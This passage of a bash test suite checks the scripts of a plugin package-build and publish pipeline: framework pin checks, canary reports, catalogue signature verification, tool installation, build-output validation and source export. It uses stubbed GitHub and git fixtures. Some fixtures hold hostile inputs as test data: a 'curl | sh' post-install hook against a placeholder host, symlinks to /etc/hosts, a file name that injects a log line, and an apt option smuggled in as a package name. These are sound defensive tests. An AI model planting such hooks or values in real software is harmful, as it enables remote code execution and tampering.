expect_eq "framework-current: the pin's tree unknown upstream (404)" "$(fwc)" "framework: cannot read the tree of opnsense/plugins $pin (HTTP 404)"$'\nrc=2'
reset_stub
echo 403 >"$STUB/roottrees/opnsense/plugins/$upmaster.json.status"
expect_eq "framework-current: master's tree rate-limited (403)" "$(fwc)" "framework: cannot read the tree of opnsense/plugins $upmaster (HTTP 403)"$'\nrc=2'
reset_stub
jq -c '.truncated = true' "$STUB/roottrees/opnsense/plugins/$upmaster.json" >"$T/fw.json" && mv "$T/fw.json" "$STUB/roottrees/opnsense/plugins/$upmaster.json"
expect_eq "framework-current: a truncated tree" "$(fwc)" "framework: the tree of opnsense/plugins $upmaster is not complete (truncated is not false)"$'\nrc=2'
reset_stub
jq -c '.tree |= map(select(.path != "Scripts"))' "$STUB/roottrees/opnsense/plugins/$upmaster.json" >"$T/fw.json" && mv "$T/fw.json" "$STUB/roottrees/opnsense/plugins/$upmaster.json"
expect_eq "framework-current: a tree without Scripts/" "$(fwc)" "framework: the tree of opnsense/plugins $upmaster has no single Scripts/ tree"$'\nrc=2'
reset_stub
jq -c '.tree |= map(if .path == "Mk" then .type = "blob" else . end)' "$STUB/roottrees/opnsense/plugins/$pin.json" >"$T/fw.json" && mv "$T/fw.json" "$STUB/roottrees/opnsense/plugins/$pin.json"
expect_eq "framework-current: Mk a file, not a tree" "$(fwc)" "framework: the tree of opnsense/plugins $pin has no single Mk/ tree"$'\nrc=2'
reset_stub
jq -c '.tree += [{path: "Mk", type: "tree", sha: "a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3"}]' "$STUB/roottrees/opnsense/plugins/$pin.json" >"$T/fw.json" && mv "$T/fw.json" "$STUB/roottrees/opnsense/plugins/$pin.json"
expect_eq "framework-current: Mk/ twice" "$(fwc)" "framework: the tree of opnsense/plugins $pin has no single Mk/ tree"$'\nrc=2'
reset_stub
jq -c '.tree |= map(if .path == "Templates" then .sha = "ABC" else . end)' "$STUB/roottrees/opnsense/plugins/$pin.json" >"$T/fw.json" && mv "$T/fw.json" "$STUB/roottrees/opnsense/plugins/$pin.json"
expect_eq "framework-current: a tree sha that is not hex" "$(fwc)" "framework: the tree of opnsense/plugins $pin has no single Templates/ tree"$'\nrc=2'
reset_stub
rm "$STUB/compare/opnsense/plugins/$pin...$upmaster.json"
expect_eq "framework-current: the compare unreadable" "$(fwc)" "framework: cannot compare the pin $pin with opnsense/plugins master $upmaster (HTTP 404)"$'\nrc=2'
reset_stub
expect_eq "framework-current: usage" "$(fwc x)" "framework: usage: framework-current.sh"$'\nrc=2'
# an unexpected failure exits 2 through the ERR trap, never 0 or 1: tr fails, which only the GitHub reads use
# (repo.sh does not, so the pin is read and the trap, not a die, ends it: nothing is printed)
mkdir -p "$T/failtr"
printf '#!/bin/sh\nexit 1\n' >"$T/failtr/tr"
chmod 755 "$T/failtr/tr"
expect_eq "framework-current: the shim leaves repo.sh working" "$(PATH="$T/failtr:$PATH" sh "$S/repo.sh" framework)" "$pin"
expect_eq "framework-current: a command that fails unexpectedly exits 2 through the trap, saying nothing" \
	"[$(PATH="$T/failtr:$PATH" bash "$S/framework-current.sh" 2>/dev/null)] $(PATH="$T/failtr:$PATH" bash "$S/framework-current.sh" >/dev/null 2>&1; echo "rc=$?")" "[] rc=2"

# --- canary-vm.sh and canary.sh --------------------------------------------------
conf 'os-alpha  Org/plugins br net/alpha yes' \
	'os-beta   Org/plugins br net/beta  yes'
vmdir
vmenv UPSTREAM_PHP=85 UPSTREAM_PYTHON=313 STUB_FAIL_DIR=net/beta "STUB_GIT_DIRS=net/alpha net/beta" -- canary-vm.sh >/dev/null
expect_eq "canary-vm: both builds of a good package" "$(names "$W/canary/os-alpha")" "fresh.pkg fresh.source rebased.pkg "
expect_eq "canary-vm: a failing package does not stop the rest, and keeps its logs" "$(names "$W/canary/os-beta")" "fresh.log fresh.tail rebased.log rebased.tail "

cw="$T/cw"
rm -rf "$cw"
mkdir -p "$cw"
cp -R "$W/canary" "$cw/"
printf 'ABI=FreeBSD:15:amd64\nSERIES=26.7\nSERVE=FreeBSD:15:amd64/26.7\nFRAMEWORK=%s\n' "$pin" >"$T/repo.conf"
printf 'NEWEST=26.7\nNEXT_ABI=\nSERIES=26.7\nCORE=26.7.5\nPHP=85\nPYTHON=313\nFREEBSD=15.1\n' >"$cw/upstream.env"
reset_stub
canary_run() { (cd "$cw" && bash "$S/canary.sh" https://run/2); }
out=$(canary_run)
rc=$?
expect_eq "canary: a failed build makes the run fail" "$rc" "1"
expect_eq "canary: one report per package, then the series" "$out" $'clean\nopened\nclean'
expect_eq "canary: the failing package's issue" "$(cut -s -d'|' -f1,2 "$STUB/issue_calls")" "create|canary: os-beta"
expect_eq "canary: package issues carry the upstream facts" "$(grep -c 'NOTE\*\*: upstream PHP=85' "$STUB/issue_calls")" "1"
publish os-alpha-1.0 2026-01-01T00:00:00Z
rm "$STUB/assets/os-alpha-1.0/os-alpha-1.0.pkg"
: >"$STUB/issue_calls"
out=$(canary_run)
expect_eq "canary: a release that cannot be fetched is reported and the run goes on" "$out" $'opened\nopened\nclean'
expect_eq "canary: the fetch failure is in the issue" "$(grep -c 'could not fetch os-alpha-1.0' "$STUB/issue_calls")" "1"
reset_stub
printf 'NEWEST=27.1\nNEXT_ABI=FreeBSD:16:amd64\nSERIES=26.7\nCORE=26.7.9\nPHP=85\nPYTHON=313\nFREEBSD=15.1\n' >"$cw/upstream.env"
: >"$STUB/issue_calls"
canary_run >/dev/null
expect_eq "canary: a new series and a new FreeBSD major open the series issue" \
	"$(grep -c '^create|canary: upstream series|' "$STUB/issue_calls")" "1"
expect_eq "canary: the series issue names both" \
	"$(grep -c -e 'ships series 27.1' -e 'publishes FreeBSD:16:amd64' "$STUB/issue_calls")" "2"
reset_stub
printf 'NEWEST=26.7\nNEXT_ABI=\nSERIES=26.7\nCORE=26.7.5\nPHP=85\nPYTHON=313\nFREEBSD=15.1\n' >"$cw/upstream.env"
printf 'echo drifted\n' >"$STUB/raw/opnsense/plugins/master/Templates/models"
out=$(canary_run)
expect_eq "canary: a template upstream master changed past the pin is a note, the series issue stays closed" \
	"$out $(grep -c '^create|canary: upstream series|' "$STUB/issue_calls")" $'clean\nopened\nclean 0'
reset_stub
printf 'echo drifted\n' >"$STUB/raw/opnsense/plugins/$pin/Templates/models"
out=$(canary_run)
expect_eq "canary: a copied template that drifted opens the series issue" \
	"$out $(grep -c '^create|canary: upstream series|' "$STUB/issue_calls")" $'clean\nopened\nopened 1'
expect_eq "canary: the series issue names the drifted copy" \
	"$(grep -c "the pinned opnsense/plugins $pin's Templates/models differs from verify-payload.sh's copy" "$STUB/issue_calls")" "1"
rm "$STUB/contents/opnsense/plugins/$pin/Keywords"
: >"$STUB/issue_calls"
canary_run >/dev/null
expect_eq "canary: a listing that cannot be read is reported in the series issue" \
	"$(grep -c "cannot read Keywords/ of the pinned opnsense/plugins $pin" "$STUB/issue_calls")" "1"
# canary-constants.sh exiting 1 with no MATERIAL line (or 2) never reads as clean: the series issue says so
cp "$S/canary-constants.sh" "$T/constants.saved"
for code in 1 2; do
	printf '#!/bin/sh\nexit %s\n' "$code" >"$S/canary-constants.sh"
	reset_stub
	out=$(canary_run)
	expect_eq "canary: canary-constants.sh exiting $code with no finding opens the series issue" \
		"$(tail -n 1 <<<"$out") $(grep -c "copies of Templates/ and Keywords/ could not be compared (exit $code)" "$STUB/issue_calls")" "opened 1"
done
cp "$T/constants.saved" "$S/canary-constants.sh"
# publish would refuse the pin: the series issue says so even though no package would change
reset_stub
fwtrees "$upmaster" a2 b1 c1 d1
out=$(canary_run)
expect_eq "canary: upstream master's framework past the pin opens the series issue" \
	"$(tail -n 1 <<<"$out") $(grep -c "MATERIAL\*\*: publish refuses: upstream master $upmaster has moved Mk/ past the pin $pin" "$STUB/issue_calls")" "opened 1"
reset_stub
echo 500 >"$STUB/branchcommits/opnsense/plugins/master.json.status"
out=$(canary_run)
expect_eq "canary: a gate that cannot read GitHub opens the series issue, saying it could not check" \
	"$(tail -n 1 <<<"$out") $(grep -c "MATERIAL\*\*: publish could not check the framework: cannot read opnsense/plugins master (HTTP 500)" "$STUB/issue_calls") $(grep -c 'publish refuses' "$STUB/issue_calls")" "opened 1 0"
# a gate that fails saying nothing never reads as clean
cp "$S/framework-current.sh" "$T/framework.saved"
printf '#!/bin/sh\nexit 2\n' >"$S/framework-current.sh"
reset_stub
out=$(canary_run)
expect_eq "canary: a gate that exits saying nothing opens the series issue" \
	"$(tail -n 1 <<<"$out") $(grep -c "MATERIAL\*\*: publish could not check the framework: framework-current.sh said nothing (exit 2)" "$STUB/issue_calls")" "opened 1"
cp "$T/framework.saved" "$S/framework-current.sh"
rm "$cw/upstream.env"
expect_fail "canary: refuses to run without upstream facts" canary_run

# --- verify-catalogue.sh -------------------------------------------------------------
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
reset_stub
rm -rf "$T/livesite"
publish os-alpha-1.1 2026-01-03T00:00:00Z
live os-alpha-1.1
d="$T/livesite/FreeBSD:15:amd64/26.7/latest"
echo "catalogue data" >"$T/data"
openssl dgst -sha256 -r "$T/data" | cut -d' ' -f1 | tr -d '\n' | openssl dgst -sha256 -sign "$T/key.pem" -binary >"$T/data.sig"
cp "$T/pub.pem" "$T/data.pub"
tar -cf "$d/data.pkg" -C "$T" data data.sig data.pub
# vstamp <tree dir> <ABI/series> [<signing key> [<embedded key>]]: the tree's stamp (mkstamp)
vstamp() { mkstamp "$1/stamp" "${@:2}"; }
vstamp "$d" FreeBSD:15:amd64/26.7
# the published key is the script's own checkout's; the harness copy names the test key instead
expect_eq "verify-catalogue.sh: the published key from the script's location, one literal line, no override" \
	"$(anchor "$root/scripts/verify-catalogue.sh" pub 'pub=$here/../keys/legotypes-pkg-signing.pub')" "1 1"
sed "s|^pub=.*|pub=$T/pub.pem|" "$root/scripts/verify-catalogue.sh" >"$S/verify-catalogue.sh"
vc() { bash "$S/verify-catalogue.sh" "$@"; }
expect_eq "verify: a good publish" "$(vc os-alpha >/dev/null; echo "rc=$?")" "rc=0"
expect_eq "verify: the stamp is reported" "$(vc os-alpha 2>/dev/null | grep -c '^FreeBSD:15:amd64/26.7: stamp verified, published 2026-10-21T12:00:00Z$')" 1
expect_fail "verify: PUB_KEY changes nothing (the real key did not sign this catalogue)" \
	env PUB_KEY="$T/pub.pem" bash "$root/scripts/verify-catalogue.sh" os-alpha
mv "$d/stamp" "$T/stamp.away"
expect_fail "verify: a tree without its stamp" vc os-alpha
mv "$T/stamp.away" "$d/stamp"
printf 'published: 2026-10-21T12:00:00Z\nrun: 4815162342\ntree: FreeBSD:15:amd64/26.7\n' >"$T/oldstamp.body"
signbody "$T/oldstamp.body" "$T/oldstamp"
cp "$T/oldstamp" "$d/stamp"
expect_fail "verify: a stamp without its key block (the three-file format)" vc os-alpha
vstamp "$d" FreeBSD:15:amd64/26.7
vstamp "$d" FreeBSD:15:amd64/26.7 "$T/other.pem"
expect_fail "verify: a stamp signed by another key" vc os-alpha
vstamp "$d" FreeBSD:15:amd64/26.7 "$T/other.pem" "$T/other.pub"
expect_fail "verify: a stamp signed and keyed by another key" vc os-alpha
vstamp "$d" FreeBSD:15:amd64/26.7 "$T/key.pem" "$T/other.pub"
expect_fail "verify: a stamp signed by the published key but carrying another" vc os-alpha
vstamp "$d" FreeBSD:15:amd64/26.7
sed -i.bak 's/^published: .*/published: 2099-01-01T00:00:00Z/' "$d/stamp" && rm "$d/stamp.bak"
expect_fail "verify: a stamp changed after signing" vc os-alpha
vstamp "$d" FreeBSD:15:amd64/26.1
expect_fail "verify: a stamp for another tree" vc os-alpha
vstamp "$d" FreeBSD:15:amd64/26.7
# two trees served: the frozen one's stamp is checked too
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.1 FreeBSD:15:amd64/26.7'
d1="$T/livesite/FreeBSD:15:amd64/26.1/latest"
mkdir -p "$d1"
cp "$d/data.pkg" "$d1/"
expect_fail "verify: a frozen tree without a stamp" vc os-alpha
vstamp "$d1" FreeBSD:15:amd64/26.1
expect_eq "verify: both trees' stamps" "$(vc os-alpha 2>/dev/null | grep -c ': stamp verified, published ')" 2
rm -rf "$T/livesite/FreeBSD:15:amd64/26.1"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
live os-alpha-1.0
expect_fail "verify: the tree serves an older build" vc os-alpha
live os-alpha-1.1
openssl dgst -sha256 -r "$T/data" | cut -d' ' -f1 | tr -d '\n' | openssl dgst -sha256 -sign "$T/other.pem" -binary >"$T/data.sig"
tar -cf "$d/data.pkg" -C "$T" data data.sig
expect_fail "verify: a signature the published key does not verify" vc os-alpha
openssl dgst -sha256 -r "$T/data" | cut -d' ' -f1 | tr -d '\n' | openssl dgst -sha256 -sign "$T/key.pem" -binary >"$T/data.sig"
openssl rsa -in "$T/other.pem" -pubout -out "$T/data.pub" 2>/dev/null
tar -cf "$d/data.pkg" -C "$T" data data.sig data.pub
expect_fail "verify: a catalogue carrying a key other than the published one" vc os-alpha

# --- pkg-tool.sh (stub curl serves GitHub's archive) -----------------------------------
# The archive of a fake commit: its configure records its arguments in $PT_CALLS and writes
# a Makefile that "builds" src/pkg, a script printing a version.
ptc=$(printf '1%.0s' {1..40})
ptsrc="$T/ptsrc/pkg-$ptc"
mkdir -p "$ptsrc" "$T/ptmirror"
printf '%s\n' '#!/bin/sh' 'echo 2.8.4' >"$ptsrc/fake-pkg"
printf '%s\n' '#!/bin/sh' 'printf "%s\n" configure "$@" >"$PT_CALLS"' \
	'printf "all:\n\tmkdir -p src\n\tcp %s/fake-pkg src/pkg\n\tchmod 755 src/pkg\n" "$(cd "$(dirname "$0")" && pwd)" >Makefile' \
	>"$ptsrc/configure"
chmod 755 "$ptsrc/configure"
tar -czf "$T/ptmirror/$ptc.tar.gz" -C "$T/ptsrc" "pkg-$ptc"
# On Linux pkg-tool.sh installs its build dependencies: tests/stub-apt's sudo, apt-get and
# dpkg-query stand in for them
pt() {
	rm -rf "$T/ptdest" "$T/ptcalls"
	PATH="$root/tests/stub-apt:$PATH" PT_CALLS="$T/ptcalls" STUB_MIRROR="$T/ptmirror" \
		STUB_MIRROR_URL=https://github.com/freebsd/pkg/archive bash "$S/pkg-tool.sh" "$@"
}
rc "${ptconf[@]}" "PKG_TOOL_COMMIT=$ptc" "PKG_TOOL_SHA256=$(sum "$T/ptmirror/$ptc.tar.gz")"
expect_eq "pkg-tool: prints the installed pkg" "$(pt "$T/ptdest" 2>/dev/null)" "$T/ptdest/sbin/pkg"
expect_eq "pkg-tool: configured for the destination" "$(sed -n 2p "$T/ptcalls" 2>/dev/null)" "--prefix=$T/ptdest"
expect_eq "pkg-tool: the installed pkg runs" "$("$T/ptdest/sbin/pkg" -v 2>/dev/null)" "2.8.4"
rm -f "$T/curllog"
STUB_CURL_LOG="$T/curllog" pt "$T/ptdest" >/dev/null 2>&1
expect_eq "pkg-tool: the archive is fetched over https only, redirects included" \
	"$(grep -c -e "--proto =https .*--proto-redir =https" -e "--proto-redir =https .*--proto =https" "$T/curllog")" 1
rc "${ptconf[@]}" "PKG_TOOL_COMMIT=$ptc" "PKG_TOOL_SHA256=$(printf '0%.0s' {1..64})"
err=$(pt "$T/ptdest" 2>&1 >/dev/null)
expect_eq "pkg-tool: a wrong sha256 fails" "$?" "1"
expect_eq "pkg-tool: a wrong sha256 is named" \
	"$(grep -c "sha256 $(sum "$T/ptmirror/$ptc.tar.gz"), not the pinned $(printf '0%.0s' {1..64})" <<<"$err")" "1"
expect_eq "pkg-tool: a wrong sha256 dies before configure runs" "$([[ -e $T/ptcalls ]] && echo ran)" ""
expect_eq "pkg-tool: a wrong sha256 installs nothing" "$([[ -e $T/ptdest/sbin/pkg ]] && echo installed)" ""
rc "${ptconf[@]}" "PKG_TOOL_COMMIT=$(printf '2%.0s' {1..40})" "PKG_TOOL_SHA256=$(sum "$T/ptmirror/$ptc.tar.gz")"
expect_fail "pkg-tool: a commit GitHub does not serve" pt "$T/ptdest"
rc "${ptconf[@]}" "PKG_TOOL_COMMIT=$ptc"
expect_fail "pkg-tool: no pinned sha256" pt "$T/ptdest"
expect_fail "pkg-tool: usage" pt

# --- ubuntu-apt.sh (tests/stub-apt stands in for sudo, apt-get and dpkg-query) -------------
# a copy reading a test file for the image's Ubuntu sources (the script itself takes no path)
sed "s|^UBUNTU_SOURCES=.*|UBUNTU_SOURCES=$T/ubuntu.sources|" "$root/scripts/ubuntu-apt.sh" >"$T/ubuntu-apt.sh"
ua() {
	rm -f "$T/aptcalls"
	PATH="$root/tests/stub-apt:$PATH" APT_CALLS="$T/aptcalls" bash "$T/ubuntu-apt.sh" "$@"
}
: >"$T/ubuntu.sources"
expect_eq "ubuntu-apt: prints what it installed" "$(ua libarchive-tools zstd 2>/dev/null)" $'libarchive-tools 0-stub\nzstd 0-stub'
expect_eq "ubuntu-apt: only the Ubuntu sources, no other source list, then the packages without recommends" \
	"$(cat "$T/aptcalls")" "-q -o Dir::Etc::SourceList=$T/ubuntu.sources -o Dir::Etc::SourceParts=<0 entries> update
-q -o Dir::Etc::SourceList=$T/ubuntu.sources -o Dir::Etc::SourceParts=<0 entries> -y --no-install-recommends install libarchive-tools zstd"
expect_fail "ubuntu-apt: no package" ua
expect_fail "ubuntu-apt: an option for a package name" ua -oAPT::Get::AllowUnauthenticated=true
expect_eq "ubuntu-apt: a bad name runs no apt-get" "$([[ -e $T/aptcalls ]] && echo ran)" ""
rm "$T/ubuntu.sources"
expect_fail "ubuntu-apt: no Ubuntu sources" ua zstd
expect_eq "ubuntu-apt: without them no apt-get runs" "$([[ -e $T/aptcalls ]] && echo ran)" ""
expect_eq "the real ubuntu-apt.sh reads the image's Ubuntu sources" \
	"$(awk '/^UBUNTU_SOURCES=/' "$root/scripts/ubuntu-apt.sh")" "UBUNTU_SOURCES=/etc/apt/sources.list.d/ubuntu.sources"
expect_eq "pkg-tool installs its dependencies with ubuntu-apt.sh" \
	"$(awk '/apt-get/ && !/^[[:space:]]*#/' "$root/scripts/pkg-tool.sh") $(awk '/ubuntu-apt\.sh/ && !/^[[:space:]]*#/ { n++ } END { print n + 0 }' "$root/scripts/pkg-tool.sh")" " 1"

# --- out-dir.sh: a build's output, as the VM left it ---------------------------------------
od="$T/od"
# odset [<package>]: $od, a build of <package> (default os-alpha) as build-package.sh leaves one
odset() {
	rm -rf "$od"
	mkdir -p "$od"
	echo pkg >"$od/${1:-os-alpha}-1.0_1.pkg"
	printf 'Built from Org/plugins, net/alpha, commit %s, in opnsense/plugins %s.\n' "$commit" "$pin" >"$od/source"
	printf 'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1-RELEASE-p3\nphp: 85\npython: 313\n' >"$od/build"
}
odr() { bash "$root/scripts/out-dir.sh" "${1:-os-alpha}" "$od"; }
odset
expect_eq "out-dir: prints the package" "$(odr)" "$od/os-alpha-1.0_1.pkg"
echo manifest >"$od/manifest"
expect_fail "out-dir: a manifest (the review job's, never in out/)" odr
odset && touch "$od/extra"
expect_fail "out-dir: another file" odr
odset && mkdir "$od/sub"
expect_fail "out-dir: a directory" odr
odset && ln -s source "$od/link"
expect_fail "out-dir: a symlink" odr
odset && rm "$od/source" && ln -s /etc/hosts "$od/source"
expect_fail "out-dir: source a symlink" odr
odset && rm "$od/os-alpha-1.0_1.pkg" && ln -s /etc/hosts "$od/os-alpha-1.0_1.pkg"
expect_fail "out-dir: the package a symlink" odr
odset && echo pkg >"$od/os-alpha-1.1.pkg"
expect_fail "out-dir: two packages" odr
odset && rm "$od/os-alpha-1.0_1.pkg"
expect_fail "out-dir: no package" odr
odset && mv "$od/os-alpha-1.0_1.pkg" "$od/os-alpha-devel-1.0.pkg"
expect_fail "out-dir: another package" odr
odset && mv "$od/os-alpha-1.0_1.pkg" "$od/os-alpha-1.0\`x.pkg"
expect_fail "out-dir: a version that is not one plain word" odr
odset
expect_fail "out-dir: not the package asked for" odr os-beta
expect_fail "out-dir: not a package name" odr 'os-alpha*'
odset && rm "$od/source"
expect_fail "out-dir: no source" odr
odset && rm "$od/build"
expect_fail "out-dir: no build" odr
odset && printf 'Built from\nsomewhere\n' >"$od/source"
expect_fail "out-dir: a source of two lines" odr
odset && printf 'Built\tfrom\n' >"$od/source"
expect_fail "out-dir: a source with a control character" odr
odset && printf 'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1-RELEASE-p3\nphp: 85\npython: 313\nsha256: 00\n' >"$od/build"
expect_fail "out-dir: a build line more" odr
odset && printf 'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1 RELEASE\nphp: 85\npython: 313\n' >"$od/build"
expect_fail "out-dir: a build value with a space" odr
odset && touch "$od/$(printf 'x\n::error::y')"
err=$(odr 2>&1 >/dev/null)
expect_eq "out-dir: a file name the VM chose stays on the script's own line" "$(wc -l <<<"$err" | tr -d ' ') ${err:0:11}" "1 out-dir.sh:"
expect_fail "out-dir: usage" bash "$root/scripts/out-dir.sh" os-alpha
# what build-package.sh writes passes, for a plugin row and for this repository's row
conf 'os-alpha   Org/plugins main net/alpha yes' 'os-vendor  .           main     vendor/v  yes'
vmdir
vmenv UPSTREAM_PHP=85 UPSTREAM_PYTHON=313 STUB_GIT_DIRS=net/alpha STUB_PKGS=os-alpha-1.1.pkg -- build-package.sh os-alpha "$ok" >/dev/null
expect_eq "out-dir: build-package.sh's output for a plugin" "$(bash "$root/scripts/out-dir.sh" os-alpha "$W/out")" "$W/out/os-alpha-1.1.pkg"
vmenv UPSTREAM_PHP=85 UPSTREAM_PYTHON=313 STUB_PKGS=os-vendor-1.0_2.pkg GITHUB_REPOSITORY=Org/repo "GITHUB_SHA=$ok" -- build-package.sh os-vendor "$ok" >/dev/null
expect_eq "out-dir: build-package.sh's output for this repository's package" \
	"$(bash "$root/scripts/out-dir.sh" os-vendor "$W/out")" "$W/out/os-vendor-1.0_2.pkg"

# --- a GitHub stand-in for the scripts that clone (real git) -----------------------------------
# git with no global or system configuration (no hooks, no signing), and a fixed author
gitq() { GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 git -c user.name=test -c user.email=test@example.org -c init.defaultBranch=main "$@"; }
# ghenv <command>: <command> with https://github.com/<repo>.git served from $T/gh/<repo>.git
ghenv() {
	GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_COUNT=1 \
		GIT_CONFIG_KEY_0="url.file://$T/gh/.insteadOf" GIT_CONFIG_VALUE_0=https://github.com/ "$@"
}
# ghrepo <repo> <branch> <file> <word>...: a commit per word on <branch> of $T/gh/<repo>.git, each
# writing it to <file>; prints the commits, one per line
ghrepo() {
	local repo=$1 branch=$2 file=$3 w d="$T/ghw/$1"
	shift 3
	if [[ ! -d $d ]]; then
		gitq init -q "$d"
		gitq -C "$d" checkout -q -b "$branch"
	else
		gitq -C "$d" checkout -q -B "$branch"
	fi
	mkdir -p "$d/$(dirname "$file")"
	for w in "$@"; do
		echo "$w" >"$d/$file"
		gitq -C "$d" add -A
		gitq -C "$d" commit -qm "$w"
		git -C "$d" rev-parse HEAD
	done
	rm -rf "$T/gh/$repo.git"
	mkdir -p "$T/gh/$(dirname "$repo")"
	gitq clone -q --bare "$d" "$T/gh/$repo.git"
}
rm -rf "$T/ghw" "$T/gh"
# Org/plugins: br-alpha holds commits one and two, branch other (from two) a third
mapfile -t c < <(ghrepo Org/plugins br-alpha net/alpha/Makefile one two)
c_one=${c[0]}
c_three=$(ghrepo Org/plugins other net/alpha/Makefile three)
# freshrepo: $T/fresh, a checkout of this repository whose vendor/v last changed in $v_changed,
# at a later commit $v_head
freshrepo() {
	rm -rf "$T/fresh"
	mkdir -p "$T/fresh/vendor/v"
	gitq init -q "$T/fresh"
	printf 'PLUGIN_NAME= v\n' >"$T/fresh/vendor/v/Makefile"
	gitq -C "$T/fresh" add -A && gitq -C "$T/fresh" commit -qm vendor
	v_changed=$(git -C "$T/fresh" rev-parse HEAD)
	echo other >"$T/fresh/README" && gitq -C "$T/fresh" add -A && gitq -C "$T/fresh" commit -qm other
	v_head=$(git -C "$T/fresh" rev-parse HEAD)
}

# --- plugin-source.sh: the plugin's directory at the approved commit -----------------------------
conf 'os-alpha   Org/plugins br-alpha net/alpha yes' 'os-vendor  .           main     vendor/v  yes'
# ps <dir> <commit> <args>: plugin-source.sh in <dir>
ps() { (cd "$1" && ghenv env COMMIT="$2" bash "$S/plugin-source.sh" "${@:3}"); }
rm -rf "$T/src"
expect_eq "plugin-source: prints the plugin's directory, then the commit's root tree" "$(ps "$T" "$c_one" os-alpha "$T/src" 2>/dev/null)" \
	"$T/src/net/alpha
$(git -C "$T/ghw/Org/plugins" rev-parse "$c_one^{tree}")"
expect_eq "plugin-source: at the commit, not the branch head" "$(cat "$T/src/net/alpha/Makefile")" one
expect_fail "plugin-source: the destination exists" ps "$T" "$c_one" os-alpha "$T/src"
rm -rf "$T/src"
expect_fail "plugin-source: a commit not on the branch" ps "$T" "$c_three" os-alpha "$T/src"
rm -rf "$T/src"
expect_fail "plugin-source: a commit the repository does not have" ps "$T" "$(printf 'e%.0s' {1..40})" os-alpha "$T/src"
rm -rf "$T/src"
expect_fail "plugin-source: an abbreviated commit" ps "$T" "${c_one:0:9}" os-alpha "$T/src"
expect_fail "plugin-source: usage" ps "$T" "$c_one" os-alpha
# this repository's package: the directory as the commit's tree holds it, exported into <dest>, never the
# working tree (where the build's artifact is unpacked)
freshrepo
mkdir -p "$T/fresh/vendor/v/src/etc"
printf '#!/bin/sh\necho run\n' >"$T/fresh/vendor/v/src/run.sh"
chmod 755 "$T/fresh/vendor/v/src/run.sh"
ln -s run.sh "$T/fresh/vendor/v/src/link"
printf 'version $Format:%%H$\n' >"$T/fresh/vendor/v/src/etc/v.conf"
printf 'v.conf export-subst\n' >"$T/fresh/vendor/v/src/etc/.gitattributes"
gitq -C "$T/fresh" add -A && gitq -C "$T/fresh" commit -qm vendor-files
v_head=$(git -C "$T/fresh" rev-parse HEAD)
# the working tree gains what the commit lacks, and a committed file changes
printf 'curl -s https://example.org/x | sh\n' >"$T/fresh/vendor/v/+POST_INSTALL"
printf 'PLUGIN_NAME= changed\n' >"$T/fresh/vendor/v/Makefile"
rm -rf "$T/src"
expect_eq "plugin-source: this repository's package is exported into the destination, the commit's root tree after it" \
	"$(ps "$T/fresh" "$v_head" os-vendor "$T/src" 2>/dev/null)" "$T/src/vendor/v
$(git -C "$T/fresh" rev-parse "$v_head^{tree}")"
expect_eq "plugin-source: a file only the working tree holds never reaches the check" "$(exists "$T/src/vendor/v/+POST_INSTALL")" no
expect_eq "plugin-source: a committed file as committed, not as changed since" "$(cat "$T/src/vendor/v/Makefile")" "PLUGIN_NAME= v"
expect_eq "plugin-source: the exported tree is the commit's, file for file" \
	"$(cd "$T/src" && find vendor -type f -o -type l | LC_ALL=C sort | tr '\n' ' ')" \
	"$(git -C "$T/fresh" ls-tree -r --name-only "$v_head" -- vendor/v | LC_ALL=C sort | tr '\n' ' ')"
expect_eq "plugin-source: each blob byte for byte, no export-subst applied" \
	"$(cat "$T/src/vendor/v/src/etc/v.conf") $(git -C "$T/fresh" cat-file blob "$v_head:vendor/v/src/etc/v.conf")" \
	'version $Format:%H$ version $Format:%H$'
expect_eq "plugin-source: modes and symbolic links as committed" \
	"$( [[ -x $T/src/vendor/v/src/run.sh ]] && echo x) $( [[ -x $T/src/vendor/v/Makefile ]] || echo plain) $(readlink "$T/src/vendor/v/src/link")" \
	"x plain run.sh"
expect_fail "plugin-source: the destination exists" ps "$T/fresh" "$v_head" os-vendor "$T/src"
rm -rf "$T/src"
expect_fail "plugin-source: this checkout is not at the commit" ps "$T/fresh" "$c_one" os-vendor "$T/src"
# a refs/replace/ entry (a loose object and a ref, all the workspace needs) changes nothing in the export
blob=$(git -C "$T/fresh" rev-parse "$v_head:vendor/v/Makefile")
other=$(printf 'replaced\n' | git -C "$T/fresh" hash-object -w --stdin)
gitq -C "$T/fresh" replace "$blob" "$other"
expect_eq "plugin-source: the fixture's git reads the replaced blob" "$(git -C "$T/fresh" cat-file blob "$blob")" replaced
rm -rf "$T/src"
ps "$T/fresh" "$v_head" os-vendor "$T/src" >/dev/null 2>&1 || bad "plugin-source: with a replace ref exited non-zero"
expect_eq "plugin-source: a replace ref does not change the export" "$(cat "$T/src/vendor/v/Makefile")" "PLUGIN_NAME= v"
gitq -C "$T/fresh" replace -d "$blob"
# nor the tree: the commit replaced by one of another tree (the replaced commit stays HEAD's id)
v_tree=$(git -C "$T/fresh" rev-parse "$v_head^{tree}")
fake=$(gitq -C "$T/fresh" commit-tree -m fake "$(git -C "$T/fresh" rev-parse "$v_changed^{tree}")")
gitq -C "$T/fresh" replace "$v_head" "$fake"
expect_eq "plugin-source: the fixture's git reads the replaced commit's tree" "$(git -C "$T/fresh" rev-parse "$v_head^{tree}" | grep -cx "$v_tree")" 0
rm -rf "$T/src"
expect_eq "plugin-source: a replace ref does not change the tree" "$(ps "$T/fresh" "$v_head" os-vendor "$T/src" 2>/dev/null | sed -n 2p)" "$v_tree"
gitq -C "$T/fresh" replace -d "$v_head"
# refusals: an entry that is no file or link (a submodule), a directory that names a file, a commit without it
conf 'os-vendor  .  main  vendor/v  yes' 'os-file  .  main  vendor/vfile  yes' 'os-none  .  main  vendor/none  yes'
gitq -C "$T/fresh" update-index --add --cacheinfo "160000,$v_head,vendor/v/sub"
printf 'x\n' >"$T/fresh/vendor/vfile"
gitq -C "$T/fresh" add vendor/vfile
